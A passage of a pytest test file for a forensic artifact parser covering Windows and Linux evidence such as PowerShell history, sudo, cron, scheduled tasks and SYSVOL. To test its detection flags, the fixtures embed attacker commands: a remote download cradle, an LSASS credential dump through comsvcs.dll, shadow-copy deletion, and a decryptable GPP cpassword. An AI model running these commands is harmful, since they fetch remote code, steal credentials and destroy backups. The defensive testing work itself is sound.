    profiles = load_profiles(cfg.all_profile_dirs)

    # HOST01: full KAPE (C/Windows/System32) + a LiveResponse beside it
    h1 = tmp_path / "HOST01_kape_20260101T000000"
    (h1 / "C" / "Windows" / "System32").mkdir(parents=True)
    (h1 / "Velociraptor" / "LiveResponse" / "results").mkdir(parents=True)
    # HOST02: LiveResponse ONLY -- no C/, matches no profile
    h2 = tmp_path / "HOST02_kape_20260101T000000"
    (h2 / "Velociraptor" / "LiveResponse" / "results").mkdir(parents=True)

    ms = detect_machines(tmp_path, profiles, avoid_vss=cfg.avoid_vss)
    assign_display_names(ms)
    by_name = {m.name: m for m in ms}

    assert set(by_name) == {"HOST01", "HOST02"}          # exactly one machine each
    assert by_name["HOST01"].profile_id == "windows_kape"
    assert by_name["HOST01"].has_lr and by_name["HOST01"].path == h1 / "C"

    lr = by_name["HOST02"]
    assert lr.profile_id == "windows_liveresponse" and lr.collector == "velociraptor"
    assert lr.os == "windows" and lr.has_lr and lr.path == h2   # base is the collection root
    assert lr.display == "HOST02-LR"
    # the LiveResponse parser applies to it (no `requires`) so the data gets parsed
    from artifact_engine.core.scheduler import _applicable
    from artifact_engine.registry import load_parsers
    assert "liveresponse" in {p.id for p in _applicable(lr, load_parsers(cfg.all_parser_dirs))}


def test_iter_access_files_loose_drop(tmp_path):
    import gzip

    from artifact_engine.handlers._webcommon import iter_access_files

    # loose drop: arbitrary names + vhost subdir + rotated .gz all offered,
    # IF their first lines look like CLF (see _looks_access_log)
    (tmp_path / "www_client_com.log").write_text(_BENIGN + "\n", encoding="utf-8")
    (tmp_path / "vhost2").mkdir()
    (tmp_path / "vhost2" / "ssl_log-20260101.gz").write_bytes(
        gzip.compress((_JETPACK + "\n").encode()))
    (tmp_path / "error.log").write_text(_BENIGN + "\n", encoding="utf-8")  # excluded (name)
    (tmp_path / "CSVs" / "Web").mkdir(parents=True)
    (tmp_path / "CSVs" / "Web" / "art_web_access.csv").write_text("x")    # own output: excluded
    (tmp_path / "run.json").write_text("{}")                          # excluded
    (tmp_path / "logs_marzo.zip").write_bytes(b"PK")                  # container: extracted
    (tmp_path / "export.tar.gz").write_bytes(b"\x1f\x8b")             # aside, so excluded
    # a full /var/log export: binary (journald, lastlog, truncated .gz) and
    # text-but-not-CLF (syslog) files are sniffed out, never regex-scanned
    (tmp_path / "journal").mkdir()
    (tmp_path / "journal" / "system.journal").write_bytes(b"LPKSHHRH\x00" * 200)
    (tmp_path / "lastlog").write_bytes(b"\x00" * 512)
    (tmp_path / "broken.gz").write_bytes(b"\x1f\x8b")
    (tmp_path / "syslog").write_text(
        "May 19 09:11:17 host systemd[1]: Started thing.\n" * 30, encoding="utf-8")
    names = {f.name for f in iter_access_files(tmp_path)}
    assert names == {"www_client_com.log", "ssl_log-20260101.gz"}

    # UAC layout ([root] present): standard dirs only, NO fallback to the tree
    uac = tmp_path / "uac"
    (uac / "[root]" / "var" / "log" / "nginx").mkdir(parents=True)
    (uac / "[root]" / "var" / "log" / "nginx" / "access.log").write_text("x")
    (uac / "loosefile.log").write_text("x")
    names = {f.name for f in iter_access_files(uac)}
    assert names == {"access.log"}

    # drop that mirrors var/log/apache2: standard match wins, no duplicates
    mirror = tmp_path / "mirror"
    (mirror / "var" / "log" / "apache2").mkdir(parents=True)
    (mirror / "var" / "log" / "apache2" / "access.log").write_text("x")
    files = list(iter_access_files(mirror))
    assert [f.name for f in files] == ["access.log"]


def test_handler_fortigate_drop(tmp_path):
    from artifact_engine.handlers import lin_fortigate
    (tmp_path / "EXPORT_fw01.log").write_text(
        # traffic (benign, no flag) - eventtime in ns
        'date=2019-05-10 time=11:37:47 logid="0000000013" type="traffic" subtype="forward" '
        'level="notice" vd="vdom1" eventtime=1557513467369913239 srcip=10.1.100.11 srcport=58012 '
        'dstip=23.59.154.35 dstport=80 proto=6 action="close" service="HTTP" dstcountry="Canada" '
        'app="HTTP.BROWSER_Firefox" utmaction="allow"\n'
        # admin login (flag) - eventtime in ns
        'date=2019-05-13 time=11:20:54 logid="0100032001" type="event" subtype="system" '
        'level="information" vd="vdom1" eventtime=1557771654587081441 logdesc="Admin login successful" '
        'user="admin" ui="ssh(172.16.200.254)" method="ssh" srcip=172.16.200.254 dstip=172.16.200.2 '
        'action="login" status="success" msg="Administrator admin logged in successfully"\n'
        # utm virus blocked (flag)
        'date=2019-05-13 time=11:45:03 logid="0211008192" type="utm" subtype="virus" '
        'eventtype="infected" level="warning" vd="vdom1" eventtime=1557773103767393505 '
        'msg="File is infected." action="blocked" service="HTTP" srcip=10.1.100.11 dstip=172.16.200.55 '
        'srcport=60446 dstport=80 filename="eicar.com" virus="EICAR_TEST_FILE" crlevel="critical"\n'
        # dns utm monitored/pass (no flag: not blocked, no crlevel)
        'date=2019-05-15 time=15:05:49 logid="1501054802" type="utm" subtype="dns" level="notice" '
        'eventtime=1557957949740931155 srcip=10.1.100.22 dstip=172.16.100.100 qname="changelogs.ubuntu.com" '
        'msg="Domain is monitored" action="pass"\n'
        # two records GLUED on one line (real-world artifact) - seconds eventtime
        'date=2019-05-13 time=16:09:43 logid="0112053200" type="event" subtype="connector" '
        'level="information" eventtime=1557788982 logdesc="IP address added" '
        'addr="54.210.36.196"date=2019-02-20 time=09:57:22 logid="0111046400" type="event" '
        'subtype="fortiextender" level="notice" eventtime=1550685442 logdesc="FortiExtender system activity"\n',
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_fortigate.run(_ctx(tmp_path, out))
    text = (out / "art_fortigate.csv").read_text(encoding="utf-8")
    lines = text.splitlines()
    assert len(lines) == 1 + 6                                  # header + 6 records (glued split)
    assert "2019-05-10 18:37:47,2019-05-10 11:37:47,,,traffic,forward" in text  # ns epoch -> UTC
    assert ",yes,admin_login,event,system" in text and "ssh(172.16.200.254)" in text
    assert ",yes,utm_virus,utm,virus" in text and "EICAR_TEST_FILE" in text
    assert ",,,utm,dns" in text                                 # monitored pass: no flag
    assert "IP address added" in text and "FortiExtender system activity" in text
    assert "2019-05-13 23:09:42" in text                        # seconds epoch -> UTC


def test_handler_fortigate_csv_export(tmp_path):
    """FortiAnalyzer CSV export: one record per line, each field a CSV cell of
    the form key=value (string values doubled-quoted), no header. Detected by the
    `fortigate*` drop name and parsed transparently alongside raw syslog."""
    import csv
    import io

    from artifact_engine.config import Config
    from artifact_engine.core.detector import detect_machines
    from artifact_engine.handlers import lin_fortigate
    from artifact_engine.registry import load_profiles

    def _fa_export(*records):
        """FortiAnalyzer CSV export: each cell is a `key=value` string; csv.writer
        does the quoting/doubling exactly like the real export."""
        buf = io.StringIO()
        w = csv.writer(buf, lineterminator="\n", quoting=csv.QUOTE_ALL)
        for rec in records:
            w.writerow([f"{k}={v}" for k, v in rec])
        return buf.getvalue()

    # a fortigate-labelled drop folder holding a CSV export
    case = tmp_path / "fortigate-fw01"
    case.mkdir()
    (case / "FW01-FGT_tlog_x.csv").write_text(_fa_export(
        # traffic accept (no flag), eventtime in ns
        [("itime", "1777219200"), ("date", "2026-04-26"), ("time", "18:00:00"),
         ("type", "traffic"), ("subtype", "forward"), ("action", "accept"),
         ("dstcountry", "Germany"), ("dstip", "203.0.113.10"), ("dstport", "443"),
         ("eventtime", "1777219200210647919"), ("logid", "0000000020"),
         ("service", "HTTPS"), ("srcip", "198.51.100.7"), ("srcport", "36706")],
        # admin login success (flag) with a comma inside a value (csv-quoted)
        [("date", "2026-04-26"), ("time", "18:05:00"), ("type", "event"),
         ("subtype", "system"), ("eventtime", "1777219500000000000"),
         ("logid", "0100032001"), ("logdesc", "Admin login successful"),
         ("user", "admin"), ("ui", "ssh(10,0,0,9)"), ("status", "success"),
         ("srcip", "10.0.0.9"), ("msg", "Administrator admin logged in")],
    ), encoding="utf-8")

    profiles = load_profiles(Config().all_profile_dirs)
    ms = detect_machines(case, profiles)
    assert [(m.collector, m.os) for m in ms] == [("fortigate", "linux")]  # name-detected

    out = case / "CSVs"
    lin_fortigate.run(_ctx(case, out))
    text = (out / "art_fortigate.csv").read_text(encoding="utf-8")
    lines = text.splitlines()
    assert len(lines) == 1 + 2
    # ns epoch -> UTC (18:00 local +0200 = 16:00 UTC); values un-quoted cleanly
    assert "2026-04-26 16:00:00,2026-04-26 18:00:00,,,traffic,forward,,accept,198.51.100.7" in text
    assert ",yes,admin_login,event,system,,," in text and "ssh(10,0,0,9)" in text  # comma-in-value kept


def test_handler_fortigate_selfgates(tmp_path):
    import pytest

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import lin_fortigate
    # acquisition layout ([root]) -> skip
    (tmp_path / "[root]").mkdir()
    with pytest.raises(HandlerSkip):
        lin_fortigate.run(_ctx(tmp_path, tmp_path / "CSVs"))
    # drop with only non-FortiOS files -> skip (probe fails)
    drop = tmp_path / "drop"
    drop.mkdir()
    (drop / "access.log").write_text('1.2.3.4 - - [x] "GET / HTTP/1.1" 200 1\n', encoding="utf-8")
    with pytest.raises(HandlerSkip):
        lin_fortigate.run(_ctx(drop, drop / "CSVs"))


def test_handler_web_access_loose_drop_end_to_end(tmp_path):
    from artifact_engine.handlers import lin_web_access
    (tmp_path / "www_client_com.log").write_text(
        '1.2.3.4 - - [19/May/2026:09:11:17 +0200] "GET /index.php?id=1 HTTP/1.1" 200 512 '
        '"-" "Mozilla/5.0"\n'
        "not a clf line\n",
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_web_access.run(_ctx(tmp_path, out))
    text = (out / "art_web_access.csv").read_text(encoding="utf-8")
    assert "2026-05-19 09:11:17 +0200,1.2.3.4,,GET,200,512,/index.php,id=1" in text  # empty edge_ip
    assert "not a clf line" not in text            # junk lines just don't match


def test_detect_machines_vss_as_separate_machines(tmp_path):
    """avoid_vss=False makes each VSS snapshot its own machine (<host>_<VSSn>)
    pointing at the VSS dir; avoid_vss=True yields only the live machine. Each VSS
    machine gets its own folder/db downstream (own path + single live volume)."""
    from artifact_engine.core.detector import detect_machines
    from artifact_engine.models import Detect, DetectClause, MachineName, ProfileManifest

    coll = tmp_path / "PC9_kape_20260618"
    for vol in ("C", "VSS1", "VSS2"):
        (coll / vol).mkdir(parents=True)
        (coll / vol / "$MFT").write_text("x", encoding="utf-8")
    profile = ProfileManifest(
        id="windows_kape", os="windows", collector="kape",
        detect=Detect(any_of=[DetectClause(exists="$MFT")]),
        machine_name=MachineName(strategy="acquisition", regex="^(.*?)_kape", fallback="dir_name"),
    )

    live_only = detect_machines(tmp_path, [profile], avoid_vss=True)
    assert [m.name for m in live_only] == ["PC9"]
    assert live_only[0].path == coll / "C"

    with_vss = detect_machines(tmp_path, [profile], avoid_vss=False)
    by_name = {m.name: m for m in with_vss}
    assert set(by_name) == {"PC9", "PC9_VSS1", "PC9_VSS2"}
    # each VSS machine points at its own dir with one live volume named after it
    assert by_name["PC9_VSS1"].path == coll / "VSS1"
    assert [v.name for v in by_name["PC9_VSS1"].volumes] == ["VSS1"]
    assert by_name["PC9_VSS1"].volumes[0].is_live
    # snapshots are flagged so on_vss=false parsers can skip them
    assert not by_name["PC9"].is_vss
    assert by_name["PC9_VSS1"].is_vss and by_name["PC9_VSS2"].is_vss


def test_detect_machines_skips_velociraptor_quicktriage_dupe(tmp_path):
    """A Velociraptor QuickTriage upload tree (uploads/.../c%3A) is a copy of the
    KAPE artifacts and also matches windows_kape; the walk must not descend into
    Velociraptor, so the host is detected ONCE (no phantom duplicate machine)."""
    from artifact_engine.core.detector import detect_machines
    from artifact_engine.models import Detect, DetectClause, MachineName, ProfileManifest

    coll = tmp_path / "PC9_kape_20260618"
    (coll / "C").mkdir(parents=True)
    (coll / "C" / "$MFT").write_text("x", encoding="utf-8")
    dupe = coll / "Velociraptor" / "QuickTriage" / "uploads" / "auto" / "c%3A"
    dupe.mkdir(parents=True)
    (dupe / "$MFT").write_text("x", encoding="utf-8")   # would match windows_kape too
    profile = ProfileManifest(
        id="windows_kape", os="windows", collector="kape",
        detect=Detect(any_of=[DetectClause(exists="$MFT")]),
        machine_name=MachineName(strategy="acquisition", regex="^(.*?)_kape", fallback="dir_name"),
    )
    ms = detect_machines(tmp_path, [profile])
    assert [m.name for m in ms] == ["PC9"]              # single machine, no phantom dupe
    assert ms[0].path == coll / "C"


def test_on_vss_false_skips_parser_on_snapshot_machines(tmp_path):
    """A manifest with on_vss=false is not scheduled on VSS machines (the live
    machine keeps it); mft_transcode ships with the flag so a snapshot doesn't
    re-pay the slowest parser for a nearly identical $MFT."""
    from artifact_engine.core.detector import Machine
    from artifact_engine.core.scheduler import _applicable
    from artifact_engine.models import ParserManifest

    heavy = ParserManifest(id="mft_like", os="windows", on_vss=False,
                           handler="x:run")
    normal = ParserManifest(id="pf_like", os="windows", handler="x:run")
    live = Machine("PC9", "windows", "kape", "windows_kape", tmp_path)
    snap = Machine("PC9_VSS1", "windows", "kape", "windows_kape", tmp_path, is_vss=True)

    assert {p.id for p in _applicable(live, [heavy, normal])} == {"mft_like", "pf_like"}
    assert {p.id for p in _applicable(snap, [heavy, normal])} == {"pf_like"}

    # the shipped manifest actually carries the flag
    from artifact_engine.config import load_config
    from artifact_engine.registry import load_parsers
    mft = next(p for p in load_parsers(load_config().all_parser_dirs)
               if p.id == "art_mft")
    assert mft.on_vss is False


def test_load_config_avoid_vss_parses_false(tmp_path, monkeypatch):
    """avoid_vss: false in YAML must read as False (not bool('false')==True)."""
    from artifact_engine import config as cfgmod
    monkeypatch.chdir(tmp_path)
    (tmp_path / "config.yaml").write_text("avoid_vss: false\n", encoding="utf-8")
    assert cfgmod.load_config().avoid_vss is False
    (tmp_path / "config.yaml").write_text("avoid_vss: true\n", encoding="utf-8")
    assert cfgmod.load_config().avoid_vss is True
    # absent -> default (skip)
    (tmp_path / "config.yaml").write_text("max_workers: 2\n", encoding="utf-8")
    assert cfgmod.load_config().avoid_vss is True


def test_load_config_emit_flags(tmp_path, monkeypatch):
    """emit_db / emit_xlsx select consolidation outputs: the .db on and the .xlsx off
    by default (v0.7.200), and `false` parsed as False."""
    from artifact_engine import config as cfgmod
    monkeypatch.chdir(tmp_path)
    # absent -> the .db on, the .xlsx off
    (tmp_path / "config.yaml").write_text("max_workers: 2\n", encoding="utf-8")
    c = cfgmod.load_config()
    assert c.emit_db is True and c.emit_xlsx is False
    (tmp_path / "config.yaml").write_text("emit_xlsx: true\n", encoding="utf-8")
    assert cfgmod.load_config().emit_xlsx is True
    # emit_xlsx: false read as False (not bool('false')==True)
    (tmp_path / "config.yaml").write_text("emit_xlsx: false\nemit_db: true\n", encoding="utf-8")
    c = cfgmod.load_config()
    assert c.emit_db is True and c.emit_xlsx is False


def test_extract_velociraptor_in_place(tmp_path):
    import zipfile

    from artifact_engine.core import extractor
    vr = tmp_path / "PC01_kape" / "Velociraptor"
    vr.mkdir(parents=True)
    z = vr / "LiveResponse.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("results/Eiffel.LiveResponse.Windows%2FWindows.System.Pslist.json", '{"Pid":1}\n')
    # QuickTriage must be ignored (redundant with KAPE parsers)
    with zipfile.ZipFile(vr / "QuickTriage.zip", "w") as zf:
        zf.writestr("results/x.json", "{}\n")
    res = extractor.extract_velociraptor(tmp_path)
    assert len(res) == 1 and res[0].ok
    assert (vr / "LiveResponse" / "results"
            / "Eiffel.LiveResponse.Windows%2FWindows.System.Pslist.json").is_file()
    assert not (vr / "QuickTriage").exists()


def test_handler_consolehost_history(tmp_path):
    from artifact_engine.handlers import win_consolehost
    ps = "AppData/Roaming/Microsoft/Windows/PowerShell"
    alice = tmp_path / "Users" / "alice" / ps / "PSReadLine"
    alice.mkdir(parents=True)
    (alice / "ConsoleHost_history.txt").write_text(
        "Get-ChildItem C:\\Temp\n"
        "iex (iwr http://10.0.0.9/p.ps1)\n"
        "powershell -enc SQBFAFgAIABpAHcAcgA=\n"
        "Get-Process |`\n  Sort-Object CPU\n",       # continuation joined
        encoding="utf-8",
    )
    bob = tmp_path / "Users" / "bob" / ps / "PSReadline"   # old lowercase variant
    bob.mkdir(parents=True)
    (bob / "ConsoleHost_history.txt").write_text(
        "rundll32 C:\\windows\\system32\\comsvcs.dll, #24 632 C:\\temp\\l.dmp full\n"
        "vssadmin delete shadows /all /quiet\n",
        encoding="utf-8",
    )
    # analyst indicator list (assets == evidence in _ctx): adds named-tooling flags
    (tmp_path / "suspicious_tools.txt").write_text(
        "shadow_delete = vssadmin\\s+delete\\s+shadows|wbadmin\\s+delete\n",
        encoding="utf-8")
    out = tmp_path / "CSVs"
    win_consolehost.run(_ctx(tmp_path, out))
    text = (out / "art_consolehost.csv").read_text(encoding="utf-8")
    assert "1,alice,,,Get-ChildItem C:\\Temp" in text
    assert "2,alice,yes,download_cradle,iex (iwr http://10.0.0.9/p.ps1)" in text
    assert "3,alice,yes,encoded_command," in text
    assert "4,alice,,,Get-Process | Sort-Object CPU" in text     # backtick re-joined
    assert "1,bob,yes,credential_access," in text                   # comsvcs #24 lsass dump
    assert "2,bob,yes,shadow_delete,vssadmin delete shadows /all /quiet" in text
    assert "`" not in text


def test_handler_consolehost_no_history_writes_nothing(tmp_path):
    from artifact_engine.handlers import win_consolehost
    (tmp_path / "Users" / "carol" / "Desktop").mkdir(parents=True)
    out = tmp_path / "CSVs"
    win_consolehost.run(_ctx(tmp_path, out))
    assert not (out / "art_consolehost.csv").exists()


def test_handler_rdp_mru_scan_merges_default_and_servers():
    from datetime import datetime

    from artifact_engine.handlers import win_rdp_mru

    class _TsKey(_FakeKey):
        def timestamp(self):
            return datetime(2026, 6, 12, 22, 53, 9)

    reg = _FakeReg({
        r"Software\Microsoft\Terminal Server Client\Default": _FakeKey(values={
            "MRU0": "srv01", "MRU1": "192.168.1.5"}),
        r"Software\Microsoft\Terminal Server Client\Servers": _FakeKey(subkeys=[
            _TsKey("SRV01", values={"UsernameHint": r"DOM\admin"}),
            _TsKey("oldhost", values={"UsernameHint": r"OLD\user",
                                      "CertHash": b"\x01\x02"}),
        ]),
    })
    ents = win_rdp_mru._scan_hive(reg)
    assert ents["srv01"]["mru"] == 0                       # merged case-insensitively
    assert ents["srv01"]["hint"] == r"DOM\admin"
    assert ents["srv01"]["last_write"] == "2026-06-12 22:53:09"
    assert ents["192.168.1.5"]["mru"] == 1
    assert ents["192.168.1.5"]["hint"] == ""               # MRU-only entry
    assert ents["oldhost"]["mru"] is None                  # Servers-only entry
    assert ents["oldhost"]["cert"] == "yes"


def test_handler_sudo_log_parses_fields_denials_and_flags(tmp_path):
    from artifact_engine.handlers import lin_sudo
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    (log / "sudo.log").write_text(
        "Sep 25 09:20:31 2024 : alice : HOST=srv ; TTY=pts/0 ; PWD=/home/alice ; "
        "USER=root ; COMMAND=/bin/su - root\n"
        "Sep 23 17:35:57 2024 : svcacct : command not allowed ; HOST=srv ; "
        "PWD=/opt/agent ; USER=root ; COMMAND=/usr/sbin/dmidecode\n"
        "Feb  9 02:18:25 2025 : ansible : HOST=srv ; TTY=pts/0 ; PWD=/home/a ; USER=root ; "
        "COMMAND=/usr/bin/sh -c 'echo OK ; PATH=/usr/sbin:/sbin /x/AnsiballZ.py'\n"
        "Mar  1 10:00:00 2025 : eve : 3 incorrect password attempts ; HOST=srv ; "
        "TTY=pts/1 ; PWD=/home/eve ; USER=root ; COMMAND=/bin/bash\n"
        "Mar  2 11:00:00 2025 : mallory : HOST=srv ; TTY=pts/2 ; PWD=/tmp ; "
        "USER=root ; COMMAND=/tmp/.x/esc.sh\n",
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_sudo.run(_ctx(tmp_path, out))
    text = (out / "art_log_sudo.csv").read_text(encoding="utf-8")
    assert "2024-09-25 09:20:31,,alice,root,pts/0,/home/alice,,/bin/su - root," in text
    assert "2024-09-23 17:35:57,,svcacct,root,,/opt/agent,command not allowed,/usr/sbin/dmidecode," in text
    # COMMAND containing " ; " is not split into fields
    assert "PATH=/usr/sbin:/sbin /x/AnsiballZ.py'\",yes" not in text
    assert "AnsiballZ.py" in text and ",ansible,root,pts/0," in text
    assert "3 incorrect password attempts,/bin/bash,yes" in text     # probing flagged
    assert ",mallory,root,pts/2,/tmp,,/tmp/.x/esc.sh,yes" in text    # staging flagged
    lines = text.splitlines()
    assert lines[1].startswith("2024-09-23")                         # sorted chronologically


def test_handler_sudo_log_absent_writes_nothing(tmp_path):
    from artifact_engine.handlers import lin_sudo
    (tmp_path / "[root]" / "var" / "log").mkdir(parents=True)
    out = tmp_path / "CSVs"
    lin_sudo.run(_ctx(tmp_path, out))
    assert not (out / "art_log_sudo.csv").exists()


def test_handler_cron_log_exec_and_crontab_changes(tmp_path):
    from artifact_engine.handlers import lin_cron_log
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    (log / "cron").write_text(
        "Jun 28 03:38:01 srv CROND[3110187]: (root) CMD (/opt/agent/run.sh >/dev/null 2>&1)\n"
        "Jun 28 04:01:01 srv run-parts[3113524]: (/etc/cron.hourly) starting 0anacron\n"
        "Jun 28 04:02:00 srv anacron[3106255]: Normal exit (1 job run)\n"
        "Jun 28 05:00:00 srv crontab[9999]: (www-data) REPLACE (www-data)\n"
        "Jun 28 05:00:01 srv crond[123]: (www-data) RELOAD (/var/spool/cron/www-data)\n"
        "Jun 28 05:01:00 srv CROND[10001]: (www-data) CMD (/tmp/.hidden/beacon.sh)\n"
        "Jun 29 06:00:00 srv /USR/SBIN/CRON[7]: (root) CMD (  /usr/bin/apt update )\n",
        encoding="utf-8",
    )
    out = tmp_path / "CSVs"
    lin_cron_log.run(_ctx(tmp_path, out))
    text = (out / "art_log_cron.csv").read_text(encoding="utf-8")
    assert "exec,root,/opt/agent/run.sh >/dev/null 2>&1," in text
    assert "crontab_replace,www-data,www-data," in text
    assert "reload,www-data,/var/spool/cron/www-data," in text
    assert "exec,www-data,/tmp/.hidden/beacon.sh,yes" in text     # staging flagged
    assert "exec,root,/usr/bin/apt update," in text               # Debian CRON variant
    assert "run-parts" not in text and "anacron" not in text      # chatter dropped


def test_handler_cron_log_absent_writes_nothing(tmp_path):
    from artifact_engine.handlers import lin_cron_log
    (tmp_path / "[root]" / "var" / "log").mkdir(parents=True)
    out = tmp_path / "CSVs"
    lin_cron_log.run(_ctx(tmp_path, out))
    assert not (out / "art_log_cron.csv").exists()


_TASK_XML = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Date>2026-06-12T10:00:00</Date><Author>DOM\\admin</Author></RegistrationInfo>
  <Triggers><BootTrigger><Enabled>true</Enabled></BootTrigger></Triggers>
  <Principals><Principal id="Author"><UserId>SYSTEM</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings><Hidden>{hidden}</Hidden><Enabled>{enabled}</Enabled></Settings>
  <Actions><Exec><Command>{cmd}</Command><Arguments>{args}</Arguments></Exec></Actions>
</Task>"""


def test_handler_tasks_disk_parses_and_flags(tmp_path):
    from artifact_engine.handlers import win_tasks_disk
    tasks = tmp_path / "Windows" / "System32" / "Tasks"
    (tasks / "Microsoft" / "Windows" / "Defrag").mkdir(parents=True)
    (tasks / "Microsoft" / "Windows" / "Defrag" / "ScheduledDefrag").write_text(
        _TASK_XML.format(hidden="false", enabled="true",
                         cmd=r"%windir%\system32\defrag.exe", args="-c"),
        encoding="utf-16",                       # BOM + UTF-16, like the real store
    )
    (tasks / "Updater").write_text(
        _TASK_XML.format(hidden="true", enabled="true",
                         cmd=r"C:\Users\Public\upd.exe", args=""),
        encoding="utf-16",
    )
    (tasks / "notxml").write_text("garbage", encoding="utf-8")   # tolerated, skipped
    out = tmp_path / "CSVs"
    win_tasks_disk.run(_ctx(tmp_path, out))
    text = (out / "art_tasks.csv").read_text(encoding="utf-8")
    lines = text.splitlines()
    # RegistrationInfo/Date is stamped in the registering user's LOCAL zone and
    # passed through verbatim -> `_local`, so it is never read as UTC by mistake
    assert lines[0].startswith("task,author,created_local,")
    assert r"\Microsoft\Windows\Defrag\ScheduledDefrag" in text
    assert "BootTrigger" in text and "SYSTEM,HighestAvailable" in text
    assert r"\Updater,DOM\admin,2026-06-12T10:00:00,SYSTEM" in text
    assert lines[1].startswith(r"\Updater")      # suspicious (hidden+staging) first
    assert lines[1].endswith(",yes")
    assert "defrag.exe -c,"in text and not lines[2].endswith(",yes")
    assert "notxml" not in text


def test_handler_tasks_disk_selfgates(tmp_path):
    import pytest

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_tasks_disk
    with pytest.raises(HandlerSkip):
        win_tasks_disk.run(_ctx(tmp_path, tmp_path / "CSVs"))


def test_handler_explorer_input_scan():
    from datetime import datetime

    from artifact_engine.handlers import win_explorer_input

    class _TsKey(_FakeKey):
        def timestamp(self):
            return datetime(2026, 6, 14, 17, 57, 30)

    # MRUListEx: entries 1, 0, then terminator -> value "1" is most recent.
    mru = b"\x01\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff"
    reg = _FakeReg({
        r"Software\Microsoft\Windows\CurrentVersion\Explorer\WordWheelQuery": _TsKey(values={
            "MRUListEx": mru,
            "0": "password\x00".encode("utf-16-le"),
            "1": "confidencial\x00".encode("utf-16-le"),
        }),
        r"Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths": _TsKey(values={
            "url1": r"\\srv01", "url2": r"C:\Users\x"}),
    })
    rows = win_explorer_input._scan_hive(reg)
    by = {(r[0], r[2]): r for r in rows}
    assert by[("search", "confidencial")][1] == 0                  # MRU says most recent
    assert by[("search", "confidencial")][3] == "2026-06-14 17:57:30"
    assert by[("search", "password")][1] == 1
    assert by[("search", "password")][3] == ""                     # only MRU0 is dated
    assert by[("typed_path", r"\\srv01")][1] == 0
    assert by[("typed_path", r"\\srv01")][3] == "2026-06-14 17:57:30"
    assert by[("typed_path", r"C:\Users\x")][3] == ""


def test_handler_rdp_mru_selfgates_and_skips_bad_hive(tmp_path):
    import pytest

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_rdp_mru
    out = tmp_path / "CSVs"
    with pytest.raises(HandlerSkip):
        win_rdp_mru.run(_ctx(tmp_path, out))               # no Users dir at all
    bad = tmp_path / "Users" / "x"
    bad.mkdir(parents=True)
    (bad / "NTUSER.DAT").write_bytes(b"not a hive")
    win_rdp_mru.run(_ctx(tmp_path, out))                   # unreadable hive -> 0 rows
    assert not (out / "art_reg_rdp_outbound.csv").exists()


def test_handler_sysvol_gpp_and_scripts(tmp_path):
    """SYSVOL parser: decrypts GPP cpassword, extracts GPP scheduled-task command,
    flags an add to a privileged group and a script from a suspicious path. Only
    runs where Windows/SYSVOL exists (domain controllers)."""
    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_sysvol

    out = tmp_path / "CSVs"
    # a member server (no SYSVOL) -> the parser skips itself
    import pytest
    with pytest.raises(HandlerSkip):
        win_sysvol.run(_ctx(tmp_path, out))

    gpo = (tmp_path / "Windows/SYSVOL/domain/Policies"
           / "{AAAAAAAA-1111-2222-3333-444444444444}")
    st = gpo / "Machine/Preferences/ScheduledTasks"
    st.mkdir(parents=True)
    (st / "ScheduledTasks.xml").write_text(
        '<?xml version="1.0"?>\n<ScheduledTasks>\n'
        ' <TaskV2 name="Updater">\n'
        '  <Properties action="C" name="Updater" runAs="NT AUTHORITY\\System">\n'
        '   <Task><Actions><Exec><Command>C:\\Users\\Public\\bt.exe</Command>'
        '<Arguments>-nop</Arguments></Exec></Actions></Task>\n'
        '  </Properties>\n </TaskV2>\n</ScheduledTasks>\n', encoding="utf-8")
    gr = gpo / "Machine/Preferences/Groups"
    gr.mkdir(parents=True)
    (gr / "Groups.xml").write_text(
        '<?xml version="1.0"?>\n<Groups>\n'
        ' <User name="svc" >\n'
        '  <Properties action="U" userName="svc" '
        'cpassword="j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw"/>\n'
        ' </User>\n'
        ' <Group name="Administrators (built-in)">\n'
        '  <Properties action="U" groupName="Administrators (built-in)">\n'
        '   <Members><Member name="CORP\\intruder" action="ADD"/></Members>\n'
        '  </Properties>\n </Group>\n</Groups>\n', encoding="utf-8")
    sc = gpo / "User/Scripts"
    sc.mkdir(parents=True)
    (sc / "scripts.ini").write_bytes(
        "\r\n[Logon]\r\n0CmdLine=ok.vbs\r\n0Parameters=\r\n"
        "1CmdLine=C:\\Windows\\Temp\\eviluser.hta\r\n1Parameters=\r\n".encode("utf-16"))

    win_sysvol.run(_ctx(tmp_path, out))

    gpp = (out / "art_sysvol_gpp.csv").read_text(encoding="utf-8")
    assert "Local*P4ssword!" in gpp                         # cpassword decrypted
    assert "C:\\Users\\Public\\bt.exe -nop" in gpp        # GPP task command line
    # cpassword row, privileged-group add and staging-dir task are all suspicious
    assert gpp.count(",yes") == 3

    scripts = (out / "art_sysvol_scripts.csv").read_text(encoding="utf-8")
    assert "ok.vbs" in scripts and "eviluser.hta" in scripts
    lines = [ln for ln in scripts.splitlines() if ".hta" in ln]
    assert lines and lines[0].endswith(",yes")             # temp-path .hta flagged


def test_sysvol_manifest_scoped_to_dc(tmp_path):
    """The shipped manifest requires SYSVOL (DC-only) and skips VSS snapshots."""
    from artifact_engine.config import load_config
    from artifact_engine.registry import load_parsers
    p = next(x for x in load_parsers(load_config().all_parser_dirs) if x.id == "art_sysvol")
    assert p.requires == ["Windows/SYSVOL"]
    assert p.on_vss is False


def _make_activitiescache(path, activities):
    """Write a minimal ActivitiesCache.db with the columns the handler reads."""
    import sqlite3
    conn = sqlite3.connect(str(path))
    conn.execute("CREATE TABLE Activity (AppId, ActivityType, Payload, "
                 "StartTime, EndTime, LastModifiedTime)")
